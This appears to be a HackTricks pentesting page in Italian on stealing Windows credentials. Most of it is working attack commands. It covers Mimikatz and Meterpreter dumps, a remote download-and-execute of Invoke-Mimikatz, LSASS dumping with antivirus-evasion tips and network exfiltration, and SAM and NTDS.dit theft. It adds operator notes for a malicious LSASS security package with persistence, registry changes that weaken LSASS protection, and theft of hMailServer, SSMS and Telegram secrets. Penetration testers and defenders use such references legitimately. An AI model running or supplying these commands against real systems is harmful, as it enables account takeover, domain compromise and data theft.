# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Furto delle credenziali di Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Credenziali con Mimikatz

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Scopri cos'altro può fare Mimikatz in** [**questa pagina**](credentials-mimikatz.md).

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Scopri qui alcune possibili protezioni delle credenziali.**](credentials-protections.md) **Queste protezioni potrebbero impedire a Mimikatz di estrarre alcune credenziali.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Credenziali con Meterpreter

Usa il [**plugin Credentials**](https://github.com/carlospolop/MSF-Credentials) **che** ho creato per **cercare password e hash** all'interno del sistema della vittima.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>Elusione degli antivirus

### Procdump + Mimikatz

Poiché **Procdump di** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**è uno strumento Microsoft legittimo**, Defender non lo rileva.\
Puoi usare questo strumento per **scaricare il processo lsass**, **scaricare il dump** ed **estrarre** le **credenziali localmente** dal dump.

Puoi anche usare [SharpDump](https://github.com/GhostPack/SharpDump).

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Questo processo viene eseguito automaticamente con [SprayKatz](https://github.com/aas-n/spraykatz): `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Nota**: alcuni **antivirus** potrebbero **rilevare** come **malevolo** l'uso di **procdump.exe per scaricare lsass.exe**, perché **rilevano** la stringa **"procdump.exe" e "lsass.exe"**. È quindi **più furtivo** **passare** come **argomento** il **PID** di lsass.exe a procdump **anziché** il **nome lsass.exe.**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>Dump di lsass con **comsvcs.dll**

Una DLL denominata **comsvcs.dll** , presente in `C:\Windows\System32`, è responsabile del **dump della memoria dei processi** in caso di arresto anomalo. Questa DLL include una **funzione** denominata **`MiniDumpW`**, progettata per essere invocata usando `rundll32.exe`.\
I primi due argomenti non sono rilevanti, mentre il terzo è suddiviso in tre componenti. L'ID del processo di cui eseguire il dump costituisce il primo componente, il percorso del file di dump rappresenta il secondo e il terzo componente è esclusivamente la parola **full**. Non esistono opzioni alternative.\
Dopo aver analizzato questi tre componenti, la DLL crea il file di dump e trasferisce in esso la memoria del processo specificato.\
È possibile utilizzare **comsvcs.dll** per eseguire il dump del processo lsass, evitando così di dover caricare ed eseguire procdump. Questo metodo è descritto in dettaglio all’indirizzo [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup>

Per l’esecuzione viene utilizzato il seguente comando:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Puoi automatizzare questo processo con** [**lssasy**](https://github.com/Hackndo/lsassy).

**Invocazione basata sull'ordinale:** `rundll32.exe` può richiamare la stessa esportazione di `comsvcs.dll` anche tramite `#+000024`, anziché specificare `MiniDump`. Nel caso segnalato, `tasklist` e `find` hanno identificato il PID di LSASS. Questo modifica la riga di comando, non i permessi necessari per eseguire il dump di LSASS. Il file di output non deve necessariamente avere l'estensione `.dmp`.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**Dump di lsass con Gestione attività**

1. Fai clic con il pulsante destro del mouse sulla barra delle applicazioni e seleziona Gestione attività
2. Fai clic su Altri dettagli
3. Cerca il processo «Local Security Authority Process» nella scheda Processi
4. Fai clic con il pulsante destro del mouse sul processo «Local Security Authority Process» e seleziona «Crea file dump».

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>Dump di lsass con procdump

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) è un eseguibile firmato da Microsoft che fa parte della suite [sysinternals](https://docs.microsoft.com/en-us/sysinternals/).

Un dump completo del sistema creato in seguito a un arresto anomalo, o una sua copia compressa in una cartella utente accessibile, può conservare materiale relativo alle credenziali utile per l’analisi offline. Nomi di file come `MEMORY.DMP` e `MEMORY.7z` sono solo indizi da verificare: controlla provenienza e accessibilità e non presumere che contengano credenziali utilizzabili o aggiornate.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>Estrazione offline delle credenziali dagli snapshot delle VM

Un backup leggibile di una VM può contenere un’**immagine della memoria guest** salvata, anche senza accesso al guest in esecuzione o a LSASS. Per VMware, individua i metadati dello snapshot `.vmsn` e il relativo `.vmem`, se presente; non confondere nessuno dei due con un’immagine disco `.vmdk`. `VMkatz` analizza gli snapshot o i file di input delle directory delle VM e può recuperare dalla memoria guest [le credenziali delle sessioni di accesso a Windows](credentials-mimikatz.md), ad esempio hash e ticket. Può anche esaminare i dischi virtuali alla ricerca di materiale SAM/LSA. Il requisito è poter accedere ai file di backup, non disporre di diritti di debug sulla VM in esecuzione.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

L’esempio descritto in Checkpoint ha recuperato l’hash NT dell’account Administrator **locale** da uno snapshot di una VM autonoma. L’autenticazione al dominio è riuscita solo dopo aver verificato separatamente il riutilizzo della password; un hash locale ricavato da un backup non è automaticamente una credenziale di dominio. Su un host con memoria limitata, VMkatz può analizzare e rilasciare le pagine in modo incrementale, ma può comunque essere preferibile copiare lo snapshot su un host di analisi con più memoria.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>Dump di lsass con PPLBlade

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) è uno strumento per il dump dei processi protetti che supporta l’offuscamento dei dump della memoria e il loro trasferimento a workstation remote senza scriverli su disco.

**Funzionalità principali**:

1. Elusione della protezione PPL
2. Offuscamento dei file di dump della memoria per eludere i meccanismi di rilevamento di Defender basati sulle firme
3. Caricamento del dump della memoria con i metodi di caricamento RAW e SMB senza salvarlo sul disco (dump fileless)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – dump di LSASS basato su SSP senza MiniDumpWriteDump

Ink Dragon distribuisce un dumper a tre fasi chiamato **LalsDumper** che non chiama mai `MiniDumpWriteDump`, quindi gli hook EDR su questa API non si attivano:<sup>[[3]](#references)</sup>

1. **Caricatore della fase 1 (`lals.exe`)** – cerca in `fdp.dll` un segnaposto composto da 32 caratteri `d` minuscoli, lo sovrascrive con il percorso assoluto di `rtu.txt`, salva la DLL modificata come `nfdp.dll` e chiama `AddSecurityPackageA("nfdp","fdp")`. Questo forza **LSASS** a caricare la DLL malevola come nuovo Security Support Provider (SSP).
2. **Fase 2 all'interno di LSASS** – quando LSASS carica `nfdp.dll`, la DLL legge `rtu.txt`, applica XOR a ogni byte con `0x20` e mappa il blob decodificato in memoria prima di trasferire l'esecuzione.
3. **Dumper della fase 3** – il payload mappato reimplementa la logica di MiniDump usando **syscall dirette** risolte a partire da nomi API sottoposti a hashing (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). Un'esportazione dedicata chiamata `Tom` apre `%TEMP%\<pid>.ddt`, scrive un dump compresso di LSASS nel file e chiude l'handle, consentendo l'esfiltrazione in un secondo momento.

Note per gli operatori:

* Tieni `lals.exe`, `fdp.dll`, `nfdp.dll` e `rtu.txt` nella stessa directory. La fase 1 sostituisce il segnaposto codificato nel file con il percorso assoluto di `rtu.txt`, quindi separarli interrompe la catena.
* La registrazione avviene aggiungendo `nfdp` a `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`. Puoi impostare tu stesso quel valore per fare in modo che LSASS ricarichi l'SSP a ogni avvio.
* I file `%TEMP%\*.ddt` sono dump compressi. Decomprimili localmente, quindi passali a Mimikatz/Volatility per estrarre le credenziali.
* Per eseguire `lals.exe` servono i diritti di amministratore/SeTcb affinché `AddSecurityPackageA` abbia esito positivo; una volta completata la chiamata, LSASS carica in modo trasparente l'SSP non autorizzato ed esegue la fase 2.
* Rimuovere la DLL dal disco non la elimina da LSASS. Puoi eliminare la voce del registro e riavviare LSASS (riavviando il sistema), oppure lasciarla per mantenere la persistenza a lungo termine.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>Estrarre gli hash SAM

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>Estrarre i segreti LSA

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Estrarre NTDS.dit dal controller di dominio di destinazione

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Estrarre la cronologia delle password di NTDS.dit dal controller di dominio di destinazione

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Mostrare l'attributo pwdLastSet per ogni account di NTDS.dit

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>Furto di SAM e SYSTEM

Questi file dovrebbero trovarsi in **posizioni** _C:\windows\system32\config\SAM_ e _C:\windows\system32\config\SYSTEM._ Tuttavia, **non puoi semplicemente copiarli nel modo consueto** , perché sono protetti.

### <span class="translation-source-anchor" id="from-registry"></span>Dal registro

Il modo più semplice per sottrarre questi file è ottenerne una copia dal registro:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Scarica** quei file sul tuo computer Kali e **estrai gli hash** usando:

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Copia shadow del volume

Puoi copiare i file protetti usando questo servizio. Devi essere amministratore.

Per un flusso di lavoro diverso che utilizza snapshot già esposti su una condivisione di rete leggibile, consulta [Versioni precedenti SMB](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### <span class="translation-source-anchor" id="using-vssadmin"></span>Uso di vssadmin

Il binario vssadmin è disponibile solo nelle versioni di Windows Server

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Ma puoi fare lo stesso da **Powershell**. Questo è un esempio di **come copiare il file SAM** (il disco rigido utilizzato è "C:" e viene salvato in C:\users\Public), ma puoi usarlo per copiare qualsiasi file protetto:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Codice tratto dal libro: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Infine, puoi anche usare lo [**script PowerShell Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) per creare una copia di SAM, SYSTEM e ntds.dit.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Credenziali di Active Directory - NTDS.dit**

Il file **NTDS.dit** è considerato il cuore di **Active Directory** e contiene dati cruciali sugli oggetti utente, sui gruppi e sulle relative appartenenze. È qui che vengono archiviati gli **hash delle password** degli utenti del dominio. Questo file è un database **Extensible Storage Engine (ESE)** e si trova in **_%SystemRoom%/NTDS/ntds.dit_**.

In questo database sono gestite tre tabelle principali:

- **Tabella dei dati**: questa tabella archivia i dettagli sugli oggetti, come utenti e gruppi.
- **Tabella dei collegamenti**: tiene traccia delle relazioni, come le appartenenze ai gruppi.
- **Tabella SD**: qui sono conservati i **descrittori di sicurezza** di ogni oggetto, che garantiscono la sicurezza e il controllo degli accessi agli oggetti archiviati.

Le ricerche di Christoffer Andersson sul livello del database descrivono queste tabelle e il loro comportamento specifico per versione in modo più dettagliato.<sup>[[8]](#references)</sup>

Windows usa _Ntdsa.dll_ per interagire con questo file, utilizzato da _lsass.exe_. Una **parte** del file **NTDS.dit** potrebbe quindi trovarsi **nella memoria di `lsass`** (probabilmente i dati a cui si è acceduto più di recente, grazie ai miglioramenti delle prestazioni ottenuti utilizzando una **cache**).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>Decrittazione degli hash contenuti in NTDS.dit

L'hash viene cifrato tre volte:

1. Decifrare la chiave di cifratura delle password (**PEK**) usando la **BOOTKEY** e **RC4**.
2. Descrittografa l'**hash** usando **PEK** e **RC4**.
3. Descrittografa l'**hash** usando **DES**.

Il **PEK** ha lo **stesso valore su ogni controller di dominio**, ma è **crittografato** all'interno di **NTDS.dit** con il **BOOTKEY** specifico del controller di dominio, proveniente dall'hive **SYSTEM** di quel controller. Pertanto, per estrarre le credenziali sono necessari sia **NTDS.dit** sia **SYSTEM** (`C:\Windows\System32\config\SYSTEM`).

Una [tecnica di reindirizzamento della tabella degli handle del kernel](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) separata può copiare un oggetto file NTDS già aperto senza VSS, ma richiede una primitiva arbitraria di lettura/scrittura del kernel sul controller di dominio.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Copiare NTDS.dit con Ntdsutil

Disponibile da Windows Server 2008.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

Puoi anche usare il trucco delle [**copie shadow del volume**](#stealing-sam-and-system) per copiare il file **ntds.dit** . Ricorda che ti servirà anche una copia del **file SYSTEM** (ancora una volta, [**estrailo dal registro oppure usa il trucco delle copie shadow del volume**](#stealing-sam-and-system)).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**Estrarre gli hash da NTDS.dit**

Una volta **ottenuti** i file **NTDS.dit** e **SYSTEM** , puoi usare strumenti come _secretsdump.py_ per **estrarre gli hash**:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Puoi anche **estrarli automaticamente** usando un account amministratore di dominio valido:

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

Per i **file NTDS.dit di grandi dimensioni** , si consiglia di estrarli usando [gosecretsdump](https://github.com/c-sto/gosecretsdump).

Infine, puoi anche usare il **modulo Metasploit**: _post/windows/gather/credentials/domain_hashdump_ oppure **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Estrarre gli oggetti di dominio da NTDS.dit in un database SQLite**

Gli oggetti NTDS possono essere estratti in un database SQLite con [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite). Vengono estratti non solo i segreti, ma anche tutti gli oggetti e i relativi attributi, per consentire ulteriori estrazioni di informazioni quando il file NTDS.dit grezzo è già stato recuperato.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

L'hive `SYSTEM` è facoltativo, ma consente di decrittografare i segreti (hash NT e LM, credenziali supplementari come password in chiaro, chiavi Kerberos o di trust, cronologie delle password NT e LM). Oltre ad altre informazioni, vengono estratti i seguenti dati: account utente e macchina con i relativi hash, flag UAC, timestamp dell'ultimo accesso e della modifica della password, descrizioni degli account, nomi, UPN, SPN, gruppi e appartenenze ricorsive, struttura e appartenenze delle unità organizzative, domini attendibili con tipo, direzione e attributi delle relazioni di trust...

## Lazagne

Scarica il binario da [qui](https://github.com/AlessandroZ/LaZagne/releases). Puoi usare questo binario per estrarre credenziali da diversi software.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>Altri strumenti per estrarre credenziali da SAM e LSASS

### Windows Credentials Editor (WCE)

Questo strumento può essere usato per estrarre credenziali dalla memoria. Scaricalo da: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Estrai le credenziali dal file SAM

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Estrai le credenziali dal file SAM

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Scaricalo da:[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) e **eseguilo** : le password verranno estratte.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Individuazione delle sessioni RDP inattive e indebolimento dei controlli di sicurezza

Il RAT FinalDraft di Ink Dragon include un tasker `DumpRDPHistory` le cui tecniche sono utili a qualsiasi red teamer:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>Raccolta di telemetria in stile DumpRDPHistory

* **Destinazioni RDP in uscita** – analizza ogni hive utente in `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`. Ogni sottochiave memorizza il nome del server, `UsernameHint` e il timestamp dell'ultima scrittura. Puoi replicare la logica di FinalDraft con PowerShell:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Prove di RDP in ingresso** – interroga il log `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` per gli ID evento **21** (accesso riuscito) e **25** (disconnessione) per identificare chi ha amministrato il sistema:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Una volta individuato l'amministratore di dominio che si connette regolarmente, esegui il dump di LSASS (con LalsDumper/Mimikatz) mentre la sua sessione **disconnessa** è ancora attiva. Il fallback CredSSP + NTLM lascia il suo verificatore e i suoi token in LSASS, che possono quindi essere riprodotti tramite SMB/WinRM per acquisire `NTDS.dit` o predisporre la persistenza nei controller di dominio.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>Modifiche al registro prese di mira da FinalDraft

Lo stesso impianto manomette anche diverse chiavi di registro per facilitare il furto di credenziali:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` disabilita Restricted Admin per RDP in ingresso; **non** abilita il pass-the-hash tramite questa modalità. Impostare il valore su `0` consente Restricted Admin sulla destinazione, ma il client deve richiedere `/RestrictedAdmin` oppure usare un criterio che imponga Restricted Admin.<sup>[[14]](#references)</sup> Il solo hash non conferisce diritti di amministratore remoto; consulta i [requisiti di autenticazione RDP](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` disabilita il filtro dei token UAC, consentendo agli amministratori locali di ottenere token senza restrizioni tramite la rete.
* `DSRMAdminLogonBehavior=2` consente all'amministratore DSRM di accedere mentre il controller di dominio è online, offrendo agli aggressori un altro account privilegiato integrato.
* `RunAsPPL=0` rimuove le protezioni PPL di LSASS, rendendo banale l'accesso alla memoria per strumenti di dump come LalsDumper.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>Credenziali di configurazione di hMailServer (dopo la compromissione)

Controlla i file di configurazione esatti `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` e `C:\ProgramData\hMailServer\hMailServer.ini` in base al layout di installazione. Un valore `[Security] AdministratorPassword=` leggibile e non vuoto è un hash della password di amministrazione di hMailServer; non è una prova della password di un amministratore di Windows. Se questa credenziale viene recuperata, qualsiasi passaggio a un account Windows richiede che il riutilizzo della password e i diritti di accesso siano verificati in modo indipendente.

Per le installazioni che usano un database SQL CE, il valore separato `[Database] Password=` nel file INI protegge il database. Nelle installazioni legacy, questo valore è cifrato con Blowfish usando la chiave statica `THIS_KEY_IS_NOT_SECRET` e scambi di endianità su parole di 4 byte. Usa la stringa esadecimale del file INI con questo frammento Python:<sup>[[2]](#references)</sup>

Verifica innanzitutto che l'account corrente possa leggere **sia** il file INI sia il corrispondente database SQL CE `.sdf`. La password del file INI protegge il database; è distinta dagli hash degli account delle caselle di posta archiviati al suo interno. Esamina o aggiorna una **copia** di un database in uso, mai il file attivo.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Con la password in chiaro, copia il database SQL CE per evitare blocchi del file, carica il provider a 32 bit e, se necessario, aggiornalo prima di interrogare gli hash:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

La colonna `accountpassword` usa il formato hash di hMailServer (modalità hashcat `1421`). Una password di una casella di posta decifrata può consentire il passaggio a un utente Windows solo se la password è riutilizzata da un account locale/di dominio e tale account dispone dei diritti necessari per l'accesso remoto.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>Intercettazione del callback di accesso LSA (LsaApLogonUserEx2)

Alcuni strumenti acquisiscono **password di accesso in chiaro** intercettando il callback di accesso LSA `LsaApLogonUserEx2`. L'idea è agganciare o avvolgere il callback del pacchetto di autenticazione, in modo da acquisire le credenziali **durante l'accesso** (prima dell'hashing), quindi scriverle su disco o restituirle all'operatore. In genere, ciò viene implementato tramite un componente ausiliario che si inietta in LSA o vi si registra, per poi registrare ogni accesso interattivo/di rete riuscito con nome utente, dominio e password.<sup>[[1]](#references)</sup>

Note operative:
- Per caricare il componente ausiliario nel percorso di autenticazione sono necessari privilegi di amministratore locale/SYSTEM.
- Le credenziali acquisite compaiono solo quando avviene un accesso (interattivo, RDP, di servizio o di rete, a seconda dell'hook).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>Credenziali delle connessioni salvate di SSMS (sqlstudio.bin)

SQL Server Management Studio (SSMS) archivia le informazioni sulle connessioni salvate in un file `sqlstudio.bin` specifico dell'utente. Strumenti di estrazione dedicati possono analizzare il file e recuperare le credenziali SQL salvate. Nelle shell che restituiscono solo l'output dei comandi, spesso il file viene esfiltrato codificandolo in Base64 e stampandolo su stdout.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

Sul lato dell'operatore, ricostruisci il file ed esegui localmente lo strumento di estrazione per recuperare le credenziali:

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Furto di sessioni e cookie del browser tramite Chrome DevTools Protocol

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Furto delle sessioni di Telegram Desktop tramite `tdata`

Telegram Desktop conserva lo stato di autorizzazione e dell'account nella directory **`tdata`** . Una sessione copiata può essere caricata da strumenti compatibili per autenticarsi senza la password dell'account, finché l'autorizzazione resta valida; se la cifratura dei dati locali è abilitata, anche il suo passcode è necessario. Una sessione autenticata può quindi esporre dati identificativi, metadati delle conversazioni e delle iscrizioni, messaggi e contenuti multimediali scaricabili.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Individuazione e acquisizione

Cerca sia le installazioni tradizionali sia quelle portatili; i nomi dei pacchetti di Microsoft Store variano, quindi individua le directory dei pacchetti che contengono `TelegramMessenge` e controllane la sottodirectory `LocalCache\Roaming`.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

